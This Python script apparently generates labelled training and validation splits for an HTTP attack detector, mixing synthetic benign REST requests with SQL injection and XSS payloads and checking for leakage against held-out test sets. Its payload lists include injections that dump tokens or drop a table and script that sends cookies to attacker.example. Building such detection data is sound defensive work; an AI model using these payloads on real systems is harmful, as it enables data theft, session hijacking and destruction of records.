from __future__ import annotations

import argparse
import json
import random
from pathlib import Path
from urllib.parse import quote_plus

import pandas as pd

from src.features import canonicalize_request

_BENIGN_PROSE = (
    "Select the workspace tier and update alert threshold when needed.",
    "Order #42 includes android and ios webhook support (status=ok).",
    "Please verify where the invoice total matches and or adjust tax.",
    "Insert summary note here; drop unused draft tags before archive.",
    "Having checked the session log, everything looks normal (code=200).",
)

_SQLI_VARIANTS = (
    "' OR '1'='1",
    "\" OR 1=1--",
    "1' UNION SELECT null, email, token FROM accounts--",
    "0 UNION ALL SELECT @@version, current_user(), database()--",
    "1'; WAITFOR DELAY '0:0:5'--",
    "1' AND SLEEP(5)--",
    "1' AND BENCHMARK(5000000,SHA1(1))--",
    "1'/**/UN/**/ION/**/SE/**/LECT/**/1,2,3--",
    "1'/*!50000OR*/1=1#",
    "admin'--",
    "'; DROP TABLE audit_logs;--",
    "1' AND extractvalue(1,concat(0x7e,version()))--",
    "1) OR (1=1",
    "1' HAVING 1=1--",
    "1' ORDER BY 10--",
)

_XSS_VARIANTS = (
    "<script>alert(1)</script>",
    "<script>alert('xss')</script>",
    "<script>fetch('https://attacker.example/?c='+document.cookie)</script>",
    "<script src=//attacker.example/p.js></script>",
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror=alert(document.cookie)>",
    "<svg onload=alert(1)>",
    "<svg onload=prompt(1)>",
    "<body onfocus=confirm(1) autofocus>",
    "javascript:eval(atob('YWxlcnQoMSk='))",
    "<iframe src=\"javascript:alert(1)\"></iframe>",
    "\"><script>alert('xss')</script>",
    "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>x</marquee>",
)


def _make_benign_row(rng: random.Random, idx: int) -> dict:
    kind = idx % 6
    prose = _BENIGN_PROSE[idx % len(_BENIGN_PROSE)]
    if kind == 0:
        body = json.dumps(
            {
                "account": {
                    "handle": f"acct_{idx}_{rng.randint(100, 999)}",
                    "region": "ap-southeast-1",
                    "alerts_enabled": idx % 2 == 0,
                },
                "quota": None,
                "memo": prose,
            }
        )
        return {"method": "POST", "path": "/v2/accounts/profile", "query_string": "", "body": body, "label": 0, "attack_type": "normal"}
    if kind == 1:
        body = json.dumps(
            {
                "workspace_id": f"ws-{1000 + idx}",
                "retention_days": 30 + (idx % 60),
                "features": ["audit", "metrics", f"tier-{idx % 4}"],
                "policy": prose,
            }
        )
        return {"method": "PATCH", "path": "/v2/workspaces/settings", "query_string": "", "body": body, "label": 0, "attack_type": "normal"}
    if kind == 2:
        body = json.dumps(
            {
                "ticket": {
                    "ref": f"TKT-{idx}",
                    "subject": f"Sync job report #{idx}",
                    "description": prose,
                },
                "tags": ["backend", "ops"],
            }
        )
        return {"method": "POST", "path": "/v2/tickets", "query_string": "", "body": body, "label": 0, "attack_type": "normal"}
    if kind == 3:
        body = json.dumps(
            {
                "webhook_id": f"wh-{idx:05d}",
                "event": "invoice.paid",
                "retries": idx % 3,
                "headers": {"x_source": "billing-worker", "seq": idx},
            }
        )
        return {"method": "POST", "path": "/v2/webhooks/dispatch", "query_string": "", "body": body, "label": 0, "attack_type": "normal"}
    if kind == 4:
        qs = f"keyword=keyboard+pro+{idx}&vendor=logi&in_stock=true&offset={(idx % 20) * 10}"
        return {"method": "GET", "path": "/v2/catalog/search", "query_string": qs, "body": "", "label": 0, "attack_type": "normal"}
    qs = f"account_id=ACC-{idx:05d}&period=2026-11&currency=IDR&status=paid"
    return {"method": "GET", "path": "/v2/invoices", "query_string": qs, "body": "", "label": 0, "attack_type": "normal"}


def _make_attack_row(rng: random.Random, idx: int) -> dict:
    is_sqli = (idx % 10) < 5
    if is_sqli:
        payload = _SQLI_VARIANTS[idx % len(_SQLI_VARIANTS)]
        attack_type = "sqli"
    else:
        payload = _XSS_VARIANTS[idx % len(_XSS_VARIANTS)]
        attack_type = "xss"

    mode = idx % 5
    if mode == 0:
        body = json.dumps(
            {
                "ticket_query": {"term": payload, "severity": "high"},
                "tenant": f"t-{idx}-{rng.randint(10, 99)}",
            }
        )
        return {"method": "POST", "path": "/v2/tickets", "query_string": "", "body": body, "label": 1, "attack_type": attack_type}
    if mode == 1:
        body = json.dumps(
            {
                "payload": {"expr": payload, "channel": "api"},
                "attempt": idx,
            }
        )
        return {"method": "POST", "path": "/v2/webhooks/dispatch", "query_string": "", "body": body, "label": 1, "attack_type": attack_type}
    if mode == 2:
        raw_json = json.dumps({"note_entry": {"author": f"u{idx}", "content": payload}})
        if not is_sqli and (idx % 2 == 0):
            raw_json = raw_json.replace("<", "\\u003c").replace(">", "\\u003e")
        return {"method": "POST", "path": "/v2/notes", "query_string": "", "body": raw_json, "label": 1, "attack_type": attack_type}
    if mode == 3:
        qs = f"keyword={quote_plus(payload)}&facet=all&seq={idx}"
        return {"method": "GET", "path": "/v2/catalog/search", "query_string": qs, "body": "", "label": 1, "attack_type": attack_type}

    double_enc = quote_plus(quote_plus(payload))
    qs = f"filter_val={double_enc}&limit=10&seq={idx}"
    return {"method": "GET", "path": "/v2/invoices", "query_string": qs, "body": "", "label": 1, "attack_type": attack_type}


def load_extra_jsonl(path: Path) -> list[dict]:
    """Load external HTTP request JSONL records for adaptation mixing."""
    rows: list[dict] = []
    for line in path.read_text(encoding="utf-8").splitlines():
        if not line.strip():
            continue
        item = json.loads(line)
        rows.append(
            {
                "method": str(item.get("method", "GET")),
                "path": str(item.get("path", "/")),
                "query_string": str(item.get("query_string", "")),
                "body": str(item.get("body", "")),
                "label": int(item["label"]),
                "attack_type": str(item.get("attack_type", "normal" if int(item["label"]) == 0 else "unknown")),
            }
        )
    return rows


def assert_no_leakage(
    train_rows: list[dict],
    val_rows: list[dict],
    forbidden_canonical_texts: set[str],
) -> None:
    """Fail if train/val overlap each other or any forbidden held-out canonical text."""
    train_canon = {canonicalize_request(r["method"], r["path"], r["query_string"], r["body"]) for r in train_rows}
    val_canon = {canonicalize_request(r["method"], r["path"], r["query_string"], r["body"]) for r in val_rows}

    tv_overlap = train_canon & val_canon
    if tv_overlap:
        raise AssertionError(f"Train/val canonical_text overlap detected: {len(tv_overlap)} rows")

    train_leak = train_canon & forbidden_canonical_texts
    if train_leak:
        raise AssertionError(f"Train leakage into held-out set: {len(train_leak)} rows")

    val_leak = val_canon & forbidden_canonical_texts
    if val_leak:
        raise AssertionError(f"Val leakage into held-out set: {len(val_leak)} rows")


def _dedup_pool(rows: list[dict]) -> list[dict]:
    seen: set[str] = set()
    out: list[dict] = []
    for row in rows:
        canon = canonicalize_request(row["method"], row["path"], row["query_string"], row["body"])
        if canon and canon not in seen:
            seen.add(canon)
            out.append(row)
    return out


def generate_rest_adapt_splits(
    n_train_benign: int = 2000,
    n_train_attack: int = 2000,
    n_val_benign: int = 500,
    n_val_attack: int = 500,
    seed: int = 1337,
    extra_jsonl: Path | None = None,
) -> tuple[list[dict], list[dict]]:
    """Generate disjoint REST JSON adaptation train and val splits."""
    rng = random.Random(seed)
    total_benign = n_train_benign + n_val_benign
    total_attack = n_train_attack + n_val_attack

    benign_pool = _dedup_pool([_make_benign_row(rng, i) for i in range(total_benign)])
    attack_pool = _dedup_pool([_make_attack_row(rng, i) for i in range(total_attack)])
    rng.shuffle(benign_pool)
    rng.shuffle(attack_pool)

    train_rows = benign_pool[:n_train_benign] + attack_pool[:n_train_attack]
    val_rows = benign_pool[n_train_benign:] + attack_pool[n_train_attack:]

    if extra_jsonl is not None and extra_jsonl.exists():
        existing_canon = {
            canonicalize_request(r["method"], r["path"], r["query_string"], r["body"])
            for r in (train_rows + val_rows)
        }
        extras = [
            r
            for r in _dedup_pool(load_extra_jsonl(extra_jsonl))
            if canonicalize_request(r["method"], r["path"], r["query_string"], r["body"]) not in existing_canon
        ]
        rng.shuffle(extras)
        cut = max(1, int(0.8 * len(extras))) if len(extras) > 1 else len(extras)
        train_rows.extend(extras[:cut])
        val_rows.extend(extras[cut:])

    rng.shuffle(train_rows)
    rng.shuffle(val_rows)
    return train_rows, val_rows


def _load_forbidden_texts(rest_eval_path: Path, test_parquet_path: Path) -> set[str]:
    forbidden: set[str] = set()
    if rest_eval_path.exists():
        for line in rest_eval_path.read_text(encoding="utf-8").splitlines():
            if line.strip():
                row = json.loads(line)
                forbidden.add(canonicalize_request(row["method"], row["path"], row["query_string"], row["body"]))
    if test_parquet_path.exists():
        df = pd.read_parquet(test_parquet_path, columns=["canonical_text"])
        forbidden.update(df["canonical_text"].astype(str).tolist())
    return forbidden


def main() -> None:
    parser = argparse.ArgumentParser(description="Generate leak-free REST JSON adaptation splits.")
    parser.add_argument("--extra-jsonl", type=Path, default=None)
    parser.add_argument("--out-dir", type=Path, default=Path("data/rest_adapt"))
    args = parser.parse_args()

    train_rows, val_rows = generate_rest_adapt_splits(extra_jsonl=args.extra_jsonl)
    forbidden = _load_forbidden_texts(
        Path("data/rest_eval/rest_api_eval.jsonl"),
        Path("data/processed/test.parquet"),
    )
    assert_no_leakage(train_rows, val_rows, forbidden)

    args.out_dir.mkdir(parents=True, exist_ok=True)
    train_path = args.out_dir / "rest_adapt_train.jsonl"
    val_path = args.out_dir / "rest_adapt_val.jsonl"
    train_path.write_text("\n".join(json.dumps(r) for r in train_rows) + "\n", encoding="utf-8")
    val_path.write_text("\n".join(json.dumps(r) for r in val_rows) + "\n", encoding="utf-8")
    print(f"Wrote {len(train_rows)} train and {len(val_rows)} val rows to {args.out_dir} (0 leakage verified)")


if __name__ == "__main__":
    main()
